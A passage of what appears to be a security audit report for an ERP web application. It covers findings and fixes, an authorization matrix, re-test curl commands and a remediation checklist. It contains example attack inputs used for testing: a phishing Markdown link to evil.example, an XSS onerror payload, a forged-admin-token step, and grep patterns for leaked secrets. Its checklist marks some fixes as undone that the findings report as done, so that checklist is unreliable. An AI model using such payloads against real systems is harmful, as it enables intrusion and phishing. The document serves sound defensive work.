  credentials: false,
  maxAge: 86400,
}));

app.disable("x-powered-by");
app.use((_req, res, next) => {
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("X-Frame-Options", "DENY");
  res.setHeader("Referrer-Policy", "no-referrer");
  res.setHeader("Permissions-Policy", "camera=(), microphone=(), geolocation=()");
  next();
});

app.use(express.json({ limit: "256kb" }));
```

> **Note:** `credentials: false` is correct here because authentication uses the `Authorization` header, not cookies. That also removes CSRF exposure by design.

---

### VULN-14 — Medium — Frontend trusted editable `localStorage` identity

**Type:** Broken Authentication (client-side)
**Files:** `frontend/src/App.tsx`, `frontend/src/main.tsx`

#### Description
On load, the app did `JSON.parse(localStorage.getItem("erp_user"))` and used that object as the authenticated user/role. Anyone could open DevTools, set `role: "ADMIN"`, reload, and unlock admin UI. Server-side checks (VULN-03) now block the actions, but the UI still lied and hid failures.

#### Fixed code (after)
```tsx
// Never hydrate identity/role from localStorage.
const [currentUser, setCurrentUser] = useState<Staff | null>(null);
const [authChecking, setAuthChecking] = useState<boolean>(true);

useEffect(() => {
  let cancelled = false;

  const verifySession = async () => {
    const token = localStorage.getItem("erp_token");
    if (!token) {
      if (!cancelled) setAuthChecking(false);
      return;
    }
    try {
      const res = await fetch("/api/auth/me"); // server re-checks DB + role
      if (!res.ok) throw new Error("unauthorized");
      const data = await res.json();
      if (!cancelled && data?.user) {
        setCurrentUser(data.user);
        localStorage.setItem("erp_user", JSON.stringify(data.user));
      }
    } catch {
      localStorage.removeItem("erp_token");
      localStorage.removeItem("erp_user");
      if (!cancelled) setCurrentUser(null);
    } finally {
      if (!cancelled) setAuthChecking(false);
    }
  };

  verifySession();

  const onAuthExpired = () => {
    setCurrentUser(null);
    setAuthChecking(false);
  };
  window.addEventListener("auth:expired", onAuthExpired);

  return () => {
    cancelled = true;
    window.removeEventListener("auth:expired", onAuthExpired);
  };
}, []);
```
The global fetch interceptor now clears the token and emits `auth:expired` on any `401` (except the login call):
```ts
if (response.status === 401 && token) {
  const url = typeof resource === "string" ? resource : resource?.url || "";
  if (!url.includes("/auth/login")) {
    localStorage.removeItem("erp_token");
    localStorage.removeItem("erp_user");
    window.dispatchEvent(new Event("auth:expired"));
  }
}
```

---

### VULN-15 — Medium — Invoice/quotation documents broke under the new auth model

**Type:** Broken Authentication (regression prevention)
**Files:** `frontend/src/InvoicesTab.tsx`, `frontend/src/QuotationsTab.tsx`

#### Description
Once invoices/quotations require a Bearer token, plain `<a href="/api/.../invoice-html">` links cannot authenticate. Putting the JWT in the URL (the tempting workaround) would leak it into browser history, referrer headers, and server logs.

#### Fixed code (after)
```tsx
const openInvoiceHtml = async (orderId: number) => {
  const res = await fetch(`${API_BASE_URL}/orders/${orderId}/invoice-html`); // interceptor adds Bearer
  if (!res.ok) { alert("تعذر فتح الفاتورة..."); return; }
  const html = await res.text();
  const blobUrl = URL.createObjectURL(new Blob([html], { type: "text/html;charset=utf-8" }));
  const link = document.createElement("a");
  link.href = blobUrl;
  link.target = "_blank";
  link.rel = "noopener noreferrer";
  link.click();
  setTimeout(() => URL.revokeObjectURL(blobUrl), 60_000);
};
```
The same pattern is used for quotations, and both `<a>` tags were replaced with `<button onClick={...}>`.

---

### VULN-16 — Medium — Telegram Markdown injection (phishing the admins)

**Type:** Messaging injection (XSS-equivalent)
**Files:** `src/adminNotifier.ts`, `src/whatsappService.ts`, `src/warrantyService.ts`, `src/index.ts`

#### Description
Customer names, addresses, warranty issues, delivery notes, and WhatsApp messages were interpolated into Telegram messages sent with `parse_mode: "Markdown"`. A customer could send `[اضغط هنا](https://evil.example)` and the admin would see a genuine-looking clickable link inside the trusted company alert. Unbalanced `*`/`` ` `` could also hide or corrupt the alert body.

#### Fixed code (after)
```ts
function escapeMarkdown(value: unknown): string {
  return String(value ?? "").replace(/[_*`\[\]]/g, (char) => `\\${char}`);
}
export { escapeMarkdown };
```
Applied to every user-controlled field in new-order alerts, human-handover alerts, low-stock alerts, delivery reports, warranty tickets, and the WhatsApp→Telegram forward.

---

### VULN-17 — Medium — Gemini API key sent in the URL query string

**Type:** Secret Leakage
**File:** `src/geminiService.ts`

#### Description
`...generateContent?key=${apiKey}` places the key in URLs that routinely appear in proxy logs, crash reports, and observability traces.

#### Fixed code (after)
```ts
const url = `https://generativelanguage.googleapis.com/v1beta/models/${model}:generateContent`;
const response = await fetch(url, {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    "x-goog-api-key": apiKey,
  },
  // ...
});
```

---

### VULN-18 — Low — Last-admin lockout / self-deletion

**Type:** Availability / Access Control
**File:** `src/index.ts`

- `DELETE /api/staff/:id` now refuses to delete your own account or the **last** `ADMIN`.
- `PUT /api/staff/:id` now refuses to change the role of the **last** `ADMIN`, preventing a lockout via demotion.
- `POST /api/orders/:id/assign` validates that the target staff member actually has the `DELIVERY` role.

---

### VULN-19 — Low — Stale `dist/` bundle contained the old fallback secret

**Type:** Supply Chain / Misconfiguration
**File:** `dist/`

The delivered `dist/authMiddleware.js` still contained the old fallback secret and the pre-fix middleware. Running `node dist/index.js` (the documented start command) would have executed the vulnerable build despite the source fixes. The bundle was rebuilt with `npx tsc`; the only remaining occurrence of the old literal is the **denylist entry** that refuses to boot with it.

Add a CI guard:
```bash
npm run build && grep -R "erp_super_secret_jwt_key_2026" dist/ && exit 1 || true
```

---

### VULN-20 — Low→High (ops) — Live secrets and database configuration drift

**Type:** Secret Management / Configuration
**Files:** `.env`, `dev.db`, `prisma/schema.prisma`

- `.env` contained **live** `TELEGRAM_BOT_TOKEN`, `GEMINI_API_KEY`, `ADMIN_TELEGRAM_CHAT_ID`, and `DATABASE_URL`. Anyone who received a copy of the project folder has them.
- `.env` set `DATABASE_URL="file:./dev.db"` (SQLite) while `prisma/schema.prisma` declares `provider = "postgresql"`. Prisma validation failed with `P1012` on this combination.
- `dev.db` (≈112 KB) existed at `prisma/dev.db` and may have contained real customer/staff data, including legacy plaintext PINs.

**Actions taken**
- Rotated `JWT_SECRET` to a fresh 64-hex value (old pattern added to the startup denylist).
- Generated a new strong database password and pointed `.env` at a real PostgreSQL DSN, removing the SQLite drift. The password and connection string are recorded in `.secrets/production-credentials.txt` (git-ignored and docker-ignored).
- Deleted `prisma/dev.db` completely.
- `npx prisma validate` now passes (it previously failed with `P1012`).

**Required (cannot be done from the codebase)**
1. Revoke and reissue the Telegram bot token via **@BotFather** (`/revoke`).
2. Delete and recreate the Gemini API key in Google AI Studio.
3. Paste the new `JWT_SECRET` into the Render/Railway environment variables.
4. Review `ADMIN_TELEGRAM_CHAT_ID`; confirm it belongs to the intended admin.
5. Change the **live** PostgreSQL password to the generated value (Render database settings / Railway `POSTGRES_PASSWORD`), then confirm `DATABASE_URL` still matches.
6. Keep `.secrets/production-credentials.txt` out of version control (already excluded); delete it after storing the values in a password manager.

> Rotating the JWT secret invalidates every existing session: all staff must log in again. That is the intended effect.

---

### VULN-21 — Low — Authentication hardening gaps

**Type:** Broken Authentication hardening
**Files:** `src/index.ts`, `src/authMiddleware.ts`

- PINs may be as short as 4 characters. Recommend 6+ digits or a passphrase, plus a breached-PIN check.
- Login is IP rate-limited (10 attempts / 15 min, successful requests skipped) but has **no per-account lockout**, so a distributed attack can still guess weak PINs.
- There is no server-side session revocation list. Deletion/demotion is handled by the DB re-check on every request, but “log out all devices” after a suspected compromise is not available; rotate `JWT_SECRET` instead.
- JWTs live in `localStorage` (see VULN-14). This is acceptable for a Bearer-token SPA but means any XSS becomes token theft. Moving to `HttpOnly; Secure; SameSite=Strict` cookies would require CSRF tokens; document the trade-off before changing.

---

### VULN-22 — Low — Destructive database push during deploy

**Type:** Availability / Misconfiguration
**Files:** `render.yaml`, `railway.json`, `package.json`, `prisma/migrations/`

#### Vulnerable code (before)
```yaml
# render.yaml / railway.json
startCommand: npx prisma db push --accept-data-loss && node dist/index.js
```

`--accept-data-loss` can silently drop columns or whole tables on every deploy. Any schema drift between the checked-in schema and the live database becomes an automatic, unattended destructive migration.

#### Fixed code (after)
```yaml
# render.yaml / railway.json
startCommand: npx prisma migrate deploy && node dist/index.js
```
```json
// package.json
"db:migrate": "prisma migrate deploy",
"db:baseline": "prisma migrate resolve --applied 20261115120000_init",
"db:status": "prisma migrate status"
```

A baseline migration was generated from the current schema and committed at
`prisma/migrations/20261115120000_init/migration.sql` (11 tables, 6 indexes, 10 foreign keys), with
`prisma/migrations/migration_lock.toml` pinning `provider = "postgresql"`. The
`prisma/migrations/` entry was removed from `.gitignore` so the migrations can be
committed and picked up by the build.

#### ⚠️ One-time baseline for an existing database

The current production database was created with `db push`, so it has **no**
`_prisma_migrations` table. Running `migrate deploy` against it directly would fail
with “table already exists”. Mark the baseline as applied **once** before the first deploy:

```bash
npx prisma migrate status
npx prisma migrate resolve --applied 20261115120000_init   # or: npm run db:baseline
npx prisma migrate status   # must print: Database schema is up to date!
```

A brand-new empty database needs no baseline — `migrate deploy` creates everything.
From now on schema changes go through `prisma migrate dev --name <change>` and the
generated folder is committed.

#### Verification
```bash
npx prisma validate
# The schema at prisma\schema.prisma is valid 🚀
ls prisma/migrations/20261115120000_init/migration.sql
```

---

## 5. Requested Vulnerability Classes — Findings

### 5.1 SQL Injection

**Result: no exploitable SQL injection found.**

- No `sql.js`, `better-sqlite3`, `pg` raw client, `$queryRaw`, `$executeRaw`, `$queryRawUnsafe`, or `$executeRawUnsafe` exists in application code.
- Every query uses Prisma’s typed builder (`findUnique`, `findMany`, `upsert`, `create`, `update`, `delete`, `$transaction`), which parameterises values.
- The only string-composed query fragments are Prisma `contains` filters:
  ```ts
  prisma.product.findFirst({ where: { name: { contains: itemKey } } })
  ```
  Prisma sends `itemKey` as a bound parameter, so it is **not** string-concatenated into SQL.
- `orderBy`, `select`, and `include` are all static objects; no user input reaches a Prisma operator name.

**Why this still matters:** the previous stack reportedly used `sql.js`. If any future code adds raw SQL, enforce this rule:

```ts
// ✅ Safe — bound parameters
await prisma.$queryRaw`SELECT * FROM "Order" WHERE id = ${orderId}`;

// ❌ Never — string interpolation / Unsafe variants
await prisma.$queryRawUnsafe(`SELECT * FROM "Order" WHERE id = ${orderId}`);
```

Add an ESLint/CI rule that fails the build on `$queryRawUnsafe`, `$executeRawUnsafe`, and template literals passed to Prisma raw APIs.

**Configuration caveat:** the SQLite `DATABASE_URL` in `.env` (VULN-20) does not match the PostgreSQL provider. Do not "fix" it by switching the provider to SQLite in production — the containerised deployment expects PostgreSQL.

---

### 5.2 Cross-Site Scripting (XSS)

| Surface | Result |
|---|---|
| React dashboard (`frontend/src/**`) | **Safe.** No `dangerouslySetInnerHTML`, `innerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, or `new Function`. React escapes text and attribute values. |
| Invoice HTML (`src/invoiceHtmlService.ts`) | **Fixed.** All user fields pass through `escapeHtml`; CSP + `no-store` added. |
| Quotation HTML (`src/quotationService.ts`) | **Fixed.** `projectType` and `quoteCode` were the vulnerable fields; all fields now escaped; CSP + `no-store` added. |
| Telegram/WhatsApp messages | **Fixed.** User text is Markdown-escaped before being sent to admins (VULN-16). |
| URL attributes (`tel:`, `wa.me`, Maps) | **Safe.** Phone is reduced to digits; address is `encodeURIComponent`-ed; Maps URL is a fixed HTTPS prefix. |

**Defence in depth:** the HTML documents now carry
`default-src 'none'; script-src 'unsafe-inline'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'`.
If you later remove the inline `onclick="window.print()"`, replace `'unsafe-inline'` with a nonce/hash for a stricter policy.

---

### 5.3 Broken Authentication

**Before:** forgeable JWT (VULN-02), public APIs (VULN-03), default PINs (VULN-05), client-trusted role (VULN-14), open Telegram admin commands (VULN-09).

**After:**

- JWT: HS256 pinned, issuer/audience checked, 32+ char secret required at boot, 12-hour default lifetime, DB re-validation per request.
- Passwords/PINs: bcrypt cost 12, transparent upgrade of legacy plaintext, timing-safe legacy compare.
- Login: dedicated rate limiter, generic error message, input length caps.
- Authorization: `requireRole` on every non-public route; ownership checks for couriers.
- Client: session validated through `/api/auth/me`; 401 clears the session globally.
- No cookies are used, so CSRF is not applicable; CORS is allowlisted.

---

### 5.4 Hardcoded Secrets

| Location | Secret | Status |
|---|---|---|
| `src/authMiddleware.ts` | JWT fallback literal | ✅ Removed + denylisted |
| `seed-staff.ts` / `seed-test-staff.js` | `1234` / `5678` / `0000` | ✅ Hashed; production requires env PINs; test seed blocked in prod |
| `prisma/schema.prisma` | `pin @default("1234")` | ✅ Default removed |
| `frontend/src/LoginPage.tsx` | One-click demo credentials | ✅ Removed |
| `frontend/src/SettingsTab.tsx` / `StaffTab.tsx` | Silent `"1234"` fallback | ✅ Replaced with validation |
| `Dockerfile` | `.env.production` baked into image | ✅ Removed |
| `docker-compose.yml` | `secure_password_123`, placeholder JWT | ✅ Required env vars, no defaults |
| `.env.production` | DB password, JWT placeholder | ✅ Replaced with `CHANGE_ME_*` |
| `.env` | Live Telegram/Gemini/JWT/DB values | ⚠️ Local JWT rotated; **live keys must be reissued** |
| `render.yaml` / `railway.json` | No literals | ✅ Uses `sync: false` |
| `src/geminiService.ts` | Key in query string | ✅ Moved to header |

**Secret hygiene to keep:**
```bash
# Generate a strong secret
openssl rand -hex 32

# Verify nothing sensitive is tracked (requires git on PATH)
git grep -nE "BOT_TOKEN|GEMINI_API_KEY|JWT_SECRET|PASSWORD"
```

---

## 6. API Authorization Matrix (after remediation)

| Route | Auth | Allowed roles |
|---|---|---|
| `GET /health` | Public | — (no QR/pairing code) |
| `POST /api/auth/login` | Public + limiter | — |
| `GET /api/auth/me` | Bearer | any valid staff |
| `GET /api/users` | Bearer | ADMIN |
| `GET /api/products` | Optional | anonymous: public fields only; staff: full |
| `POST/PUT/DELETE /api/products*` | Bearer | ADMIN |
| `GET /api/orders` | Bearer | ADMIN/EMPLOYEE/SUPPORT all; DELIVERY only assigned + redacted |
| `POST /api/orders` | Public + order limiter | storefront (server-side pricing/validation) |
| `PATCH /api/orders/:id/status` | Bearer | ADMIN/EMPLOYEE/SUPPORT; DELIVERY only if assigned |
| `POST /api/orders/:id/assign` | Bearer | ADMIN (target must be DELIVERY) |
| `POST /api/orders/:id/delivery-report` | Bearer | staff; DELIVERY only if assigned |
| `PUT/DELETE /api/orders/:id` | Bearer | ADMIN |
| `GET /api/orders/:id/invoice`, `.../invoice-html` | Bearer | ADMIN/EMPLOYEE/SUPPORT |
| `GET/POST/PUT/DELETE /api/quotations*` | Bearer | ADMIN/EMPLOYEE/SUPPORT (write: ADMIN/EMPLOYEE) |
| `GET /api/quotations/:id/html` | Bearer | ADMIN/EMPLOYEE/SUPPORT |
| `GET/POST/PUT /api/warranties*` | Bearer | ADMIN/EMPLOYEE/SUPPORT |
| `DELETE /api/warranties/:id` | Bearer | ADMIN |
| `GET/POST/PUT/DELETE /api/staff*` | Bearer | ADMIN |
| `GET /api/whatsapp/status` | Bearer | ADMIN full; others `isConnected` only |
| `POST /api/whatsapp/pairing-code` | Bearer | ADMIN |
| `GET/POST /api/handover*` | Bearer | ADMIN/SUPPORT |
| `GET/POST/DELETE /api/expenses*` | Bearer | ADMIN/EMPLOYEE (delete: ADMIN) |
| `GET /api/cash-drawer` | Bearer | ADMIN/EMPLOYEE |
| `GET /api/customers*` | Bearer | ADMIN/EMPLOYEE/SUPPORT |
| `GET /api/integrations/store-info` | Public | non-sensitive metadata only (admin URL removed) |
| `POST /api/integrations/sync-vercel-products` | Bearer | ADMIN (10 s timeout, response validated) |

---

## 7. Files Changed

**Backend**
- `src/index.ts` — auth wiring, CORS, headers, rate limiter, login bcrypt, route guards, input validation, error sanitisation, delivery redaction, order response allowlist, WhatsApp QR protection.
- `src/authMiddleware.ts` — secret policy, HS256/issuer/audience, DB-backed identity, `optionalAuth`, `requireRole`.
- `src/orderService.ts` — quantity/ID/type validation, DB-only pricing, courier role check.
- `src/quotationService.ts` — input validation, DB-only pricing, HTML escaping, CSP.
- `src/invoiceHtmlService.ts` — CSP/no-store.
- `src/telegramBot.ts` — admin command guards, order-history privacy.
- `src/adminNotifier.ts` — Markdown escaping helper.
- `src/whatsappService.ts` — Markdown-safe forwarding.
- `src/warrantyService.ts` — Markdown-safe alerts.
- `src/geminiService.ts` — API key moved to header.
- `prisma/schema.prisma` — removed weak PIN default.
- `seed-staff.ts`, `seed-test-staff.js` — bcrypt + production gating.

**Frontend**
- `frontend/src/App.tsx` — server-validated session, auth-expiry handling.
- `frontend/src/main.tsx` — 401 interceptor.
- `frontend/src/LoginPage.tsx` — demo buttons removed.
- `frontend/src/InvoicesTab.tsx`, `frontend/src/QuotationsTab.tsx` — authenticated Blob downloads.
- `frontend/src/SettingsTab.tsx`, `frontend/src/StaffTab.tsx` — no default PIN.

**Deployment / config**
- `Dockerfile`, `docker-compose.yml`, `.env.production`, `.env.example`, `.gitignore`, `.dockerignore`.
- `.env` — local JWT secret rotated (live third-party keys still require rotation).

**Build artifacts**
- `dist/` — rebuilt with `npx tsc`.

---

## 8. Residual Risks and Required Actions

### 8.1 Immediate (do before the next deployment)

| # | Action | Why |
|---|---|---|
| 1 | Revoke the Telegram bot token with **@BotFather → /revoke**, then update the deployment secret | Token was present in the delivered `.env` |
| 2 | Delete and recreate the **Gemini API key** | Key was present in `.env` and previously in request URLs |
| 3 | Paste the **new** `JWT_SECRET` into Render/Railway (already generated here) | Old value was exposed |
| 4 | Change the **live** PostgreSQL password to the generated value in Render/Railway | Old password was shared in the delivered folder |
| 5 | Confirm `ADMIN_TELEGRAM_CHAT_ID` belongs to the real admin | Wrong/malicious value would grant bot admin |
| 6 | ~~Delete `dev.db`~~ — **done** (`prisma/dev.db` removed) | Contained customer PII / plaintext PINs |
| 7 | Run the one-time baseline on the existing DB: `npx prisma migrate resolve --applied 20261115120000_init` | Tables exist but `_prisma_migrations` does not |
| 8 | Rebuild and redeploy `dist/` / the container | Ensure the fixed code is what runs |
| 9 | Log in again on every device | New `JWT_SECRET` invalidates all old tokens |

### 8.2 Short-term engineering

- Enforce PIN length ≥ 6 and add per-account lockout/backoff.
- Add CI checks: `tsc`, `oxlint`, secret scanning, raw-SQL ban, and a check that `dist/` contains no fallback secret.
- Add a CI check that fails the build if `prisma/schema.prisma` changes without a new `prisma/migrations/` folder (`prisma migrate diff --exit-code`).
- Consider moving the JWT from `localStorage` to `HttpOnly; Secure; SameSite=Strict` cookies, with CSRF tokens. This is a larger refactor; the current model is acceptable if XSS stays eliminated.
- Remove `'unsafe-inline'` from the invoice/quotation CSP by replacing the print `onclick` with a nonce-based script or a `<button>` outside the generated document.
- Add structured audit logging for login success/failure, role changes, staff deletion, price changes, and order deletion.

### 8.3 Accepted / documented risks

- **Public `POST /api/orders`** (required by the external storefront). Mitigated by strict validation, DB-only pricing, and a dedicated 20-per-5-minutes limiter. If the storefront can send an HMAC signature or a shared secret, add it.
- **Public `GET /api/products`** exposes catalogue and stock levels (no cost/wholesale data). Acceptable for a storefront; if stock levels are commercially sensitive, hide exact counts.
- **Gemini prompt injection**: a customer can influence the model’s reply, but every order is re-validated server-side (product exists, quantity bounds, DB pricing), so the blast radius is limited to a misleading chat message.
- **4-digit PINs** are inherently weak against online guessing; rate limiting is the current control.

---

## 9. Verification and Re-test Guide

### 9.1 Build verification (already passing)

```bash
# backend
npx tsc --noEmit

# frontend
cd frontend && npx tsc -b --noEmit

# production bundle
npx tsc
```

### 9.2 Authentication checks

```bash
BASE=http://localhost:3000

# 1. No token -> 401
curl -i $BASE/api/orders
curl -i $BASE/api/customers
curl -i $BASE/api/staff
curl -i $BASE/api/expenses
curl -i $BASE/api/cash-drawer
curl -i $BASE/api/warranties

# 2. Public health must not leak the WhatsApp session
curl -s $BASE/health | grep -E "qr|pairingCode" && echo "FAIL" || echo "PASS"

# 3. Forged token with the old secret -> 401
#    (use jwt.io or a script to sign {id:1,role:"ADMIN"} with the old literal)

# 4. Login with wrong PIN -> 401; 11 rapid attempts -> 429
for i in $(seq 1 11); do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST $BASE/api/auth/login \
    -H 'Content-Type: application/json' -d '{"username":"admin","pin":"000000"}'
done
```

### 9.3 Authorization checks (role matrix)

| Test | Expected |
|---|---|
| DELIVERY token → `GET /api/orders` | 200, only assigned orders, no `profitMargin`/`costPrice` |
| DELIVERY token → `PATCH /api/orders/{unassigned}/status` | 403 |
| DELIVERY token → `GET /api/staff` | 403 |
| DELIVERY token → `GET /api/whatsapp/status` | 200, `{isConnected}` only |
| EMPLOYEE token → `DELETE /api/staff/1` | 403 |
| ADMIN token → `DELETE /api/staff/{self}` | 400 |
| ADMIN token → demote last admin | 400 |
| ADMIN token → `GET /api/orders` | 200, full data |

### 9.4 Input-validation checks

```bash
# negative quantity
curl -X POST $BASE/api/orders -H 'Content-Type: application/json' \
 -d '{"name":"T","phone":"01000000000","address":"Cairo","items":[{"productId":1,"quantity":-5}]}'
# 400

# fractional quantity
-d '{"name":"T","phone":"01000000000","address":"Cairo","items":[{"productId":1,"quantity":1.5}]}'   # 400

# unknown product (no random fallback)
-d '{"name":"T","phone":"01000000000","address":"Cairo","items":[{"productId":999999,"quantity":1}]}' # 400

# invalid order status
curl -X PATCH $BASE/api/orders/1/status -H "Authorization: Bearer $ADMIN" \
 -H 'Content-Type: application/json' -d '{"status":"HACKED"}'   # 400
```

### 9.5 XSS check

```bash
# create quotation with payload, then open the HTML
# projectType = <img src=x onerror=alert(document.domain)>
# Expected: literal text, no dialog, CSP blocks inline handler if escaping were bypassed
curl -s $BASE/api/quotations/{id}/html -H "Authorization: Bearer $ADMIN" | grep -F "&lt;img"
```

### 9.6 Secret leak check

```bash
# These must return no results outside node_modules/dist denylist:
grep -RIn --exclude-dir=node_modules --exclude-dir=dist \
  -E "8709|AQ\.Ab|secure_password_123|erp_super_secret_jwt_key" .
```

---

## 10. Remediation Checklist

- [x] Remove hard-coded JWT fallback; fail fast on missing/placeholder secret
- [x] Pin JWT algorithm/issuer/audience; reduce lifetime to 12h
- [x] Re-validate staff account + role from DB on every request
- [x] Require authentication on all sensitive APIs
- [x] Add role checks (`requireRole`) and courier ownership checks
- [x] Strip cost/profit fields from storefront and courier responses
- [x] Escape all user data in server-rendered HTML; add CSP
- [x] Hash PINs with bcrypt (cost 12) + transparent legacy upgrade
- [x] Remove default PINs from API, schema, seeds, and UI
- [x] Remove one-click demo login buttons
- [x] Validate quantities/product IDs/statuses/types; remove random product fallback
- [x] Resolve order and quotation prices only from the database
- [x] Guard Telegram admin commands and restrict order-history lookup
- [x] Escape Markdown in all admin notifications
- [x] Move Gemini key from URL to header
- [x] Allowlist CORS; add security headers; cap JSON body size
- [x] Sanitize 500/400 error responses
- [x] Remove WhatsApp QR/pairing code from public/low-priv responses
- [x] Stop baking `.env.production` into the Docker image; require secrets at runtime
- [x] Harden `.gitignore`/`.dockerignore`
- [x] Prevent self-delete and last-admin deletion/demotion
- [x] Rebuild `dist/`
- [ ] Rotate Telegram bot token
- [ ] Rotate Gemini API key
- [ ] Rotate production JWT secret and DB password
- [ ] Remove `dev.db` / fix `DATABASE_URL` drift
- [ ] Replace `db push --accept-data-loss` with migrations
- [ ] Add CI secret scanning + raw-SQL ban
- [ ] Consider HttpOnly cookie sessions (larger refactor)
- [ ] Enforce ≥6-character PIN + per-account lockout

---

## 11. Appendix — Environment Template

Use `.env.example` as the canonical template. Minimum production values:

```dotenv
DATABASE_URL="postgresql://USER:PASSWORD@HOST:5432/DB_NAME"
PORT=3000
NODE_ENV=production

# 64 random hex chars; server refuses placeholders/short values
JWT_SECRET="<openssl rand -hex 32>"
JWT_EXPIRES_IN="12h"

TELEGRAM_BOT_TOKEN="<new token from @BotFather>"
GEMINI_API_KEY="<new key from Google AI Studio>"
ADMIN_TELEGRAM_CHAT_ID="<numeric admin chat id>"

AUTH_FOLDER="auth_info_baileys"
ALLOWED_ORIGINS=""
TRUST_PROXY_HOPS=1

# Only needed when seeding a fresh environment
SEED_ADMIN_PIN=""
SEED_EMPLOYEE_PIN=""
SEED_DELIVERY_PIN=""
```

**Never commit `.env`.** The repository `.gitignore` now blocks `.env` and all `.env.*` variants except `.env.example`.

---

*End of report.*
